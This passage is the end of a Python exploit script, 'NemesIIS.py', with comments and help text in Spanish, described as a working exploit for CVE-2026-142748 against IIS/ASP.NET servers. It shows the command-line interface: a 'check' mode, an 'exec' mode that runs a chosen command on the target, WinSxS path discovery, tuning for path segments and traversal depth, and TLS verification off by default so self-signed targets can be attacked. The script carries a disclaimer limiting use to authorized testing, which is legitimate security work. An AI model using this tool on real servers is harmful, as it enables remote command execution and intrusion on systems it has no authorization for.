            sys.stdout.write(out + "\n")
        if err:
            sys.stderr.write(err + "\n")
        return 0

    _report_failure(args, status, tried, viable, body)
    return 1



def build_parser():
    parser = argparse.ArgumentParser(
        prog="NemesIIS.py",
        description="Exploit funcional de CVE-2026-142748 (NemesIIS) — "
                    "solo para pruebas de seguridad con autorización escrita",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Ejemplos:\n"
               "  # Descubrir el candidato y confirmar\n"
               "  python NemesIIS.py check --target http://192.0.2.10\n"
               "\n"
               "  # Ejecutar comando: descubre el candidato y lo cachea automáticamente\n"
               "  python NemesIIS.py exec  --target http://192.0.2.10 --cmd whoami\n"
               "\n"
               "  # Fijar el candidato manualmente (salta el descubrimiento)\n"
               "  python NemesIIS.py exec  --target http://192.0.2.10 \\\n"
               "      --winsxs x86_netfx4-aspnet_webadmin_..._ef6ed2fb18694515 --cmd whoami\n"
               "\n" + DISCLAIMER + "\n",
    )
    sub = parser.add_subparsers(dest="mode", required=True)

    def common(p):
        p.add_argument("--target", required=True,
                       help="URL del sitio objetivo, p. ej. http://192.0.2.10")
        p.add_argument("--technique", choices=("universal", "page", "page-cookieless"),
                       default="universal",
                       help="universal=página de WinSxS (no requiere página existente); "
                            "page=estilo VulnCheck (requiere página VB existente, limitada por maxUrlLength); "
                            "page-cookieless=página VB existente + sesión sin cookie (recomendado)")
        p.add_argument("--page", help="página usada por la técnica page, p. ej. /v.aspx")
        p.add_argument("--page-path", help="ruta relativa de página usada por universal, p. ej. "
                                           "Windows/WinSxS/<dir>/default.aspx")
        p.add_argument("--winsxs", action="append", metavar="DIR",
                       help="nombre de directorio WinSxS, repetible; si se indica no se lee la tabla "
                            "(y desactiva el auto-descubrimiento)")
        p.add_argument("--winsxs-file", metavar="PATH",
                       help="tabla de candidatos personalizada (por defecto winsxs.txt en el mismo directorio)")
        p.add_argument("--base-path", default="/", help="directorio virtual de la aplicación, por defecto /")
        p.add_argument("--nonce", help="cadena hex de 8 caracteres (por defecto aleatoria)")
        p.add_argument("--max-segment", type=int, default=MAX_SEGMENT_DEFAULT,
                       help="UrlSegmentMaxLength de http.sys, por defecto 260; "
                            "súbelo si el objetivo ha modificado el registro")
        p.add_argument("--dots", type=int, default=DOTS_DEFAULT,
                       help="número de segmentos '...', por defecto %d. Sitios "
                            "con webroot muy profundo (Exchange/SharePoint) "
                            "pueden necesitar más" % DOTS_DEFAULT)
        p.add_argument("--timeout", type=float, default=15.0)
        p.add_argument("--verify-tls", action="store_true",
                       help="activa la validación del certificado TLS. Desactivada por defecto: "
                            "así se puede atacar directamente a objetivos con certificados "
                            "autofirmados o cuyo CN no coincide con la IP")
        p.add_argument("--insecure", action="store_true", help=argparse.SUPPRESS)
        p.add_argument("--proxy", help="proxy HTTP host:port (HTTPS vía CONNECT)")
        p.add_argument("--verbose", action="store_true")
        p.add_argument("--dry-run", action="store_true",
                       help="solo imprime la ruta de la petición (no envía)")
        p.add_argument("--stop-on-first", action="store_true",
                       help="no probar más directorios WinSxS tras el primer fallo")
        p.add_argument("--no-cache", action="store_true",
                       help="no leer ni escribir la caché de candidatos")
        p.add_argument("--cache-file", default=CACHE_FILE_DEFAULT,
                       help="ruta de la caché de candidatos "
                            "(por defecto .nemesiis_cache junto al script)")

    p_check = sub.add_parser("check", help="verificar si la vulnerabilidad existe")
    common(p_check)
    p_check.set_defaults(func=cmd_check)

    p_exec = sub.add_parser("exec", help="ejecutar un comando")
    common(p_exec)
    p_exec.add_argument("--cmd", required=True, help="comando a ejecutar (obligatorio)")
    p_exec.add_argument("--read-retries", type=int, default=3,
                        help="reintentos para recuperar la salida, por defecto 3")
    p_exec.add_argument("--read-delay", type=float, default=0.5,
                        help="segundos entre reintentos de read, por defecto 0.5")
    p_exec.add_argument("--refresh-cache", action="store_true",
                        help="ignorar la caché y volver a descubrir el candidato")
    p_exec.add_argument("--no-fallback", action="store_true",
                        help="si el candidato auto-descubierto falla, no probar el resto")
    p_exec.set_defaults(func=cmd_exec)

    return parser


def main(argv=None):
    args = build_parser().parse_args(argv)

    banner()

    if getattr(args, "technique", None) in ("page", "page-cookieless") \
            and not getattr(args, "page", None):
        raise SystemExit("[!] --technique %s requiere indicar también "
                         "--page /v.aspx" % args.technique)

    if getattr(args, "nonce", None) and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        raise SystemExit("[!] --nonce debe ser un hex de 8 caracteres en minúsculas")

    try:
        return args.func(args)
    except NetError as exc:
        bad(exc)
        return 1
    except KeyboardInterrupt:
        warn("Interrumpido")
        return 130
    except OSError as exc:
        bad("Error de sistema: %s" % exc)
        return 1


if __name__ == "__main__":
    sys.exit(main())
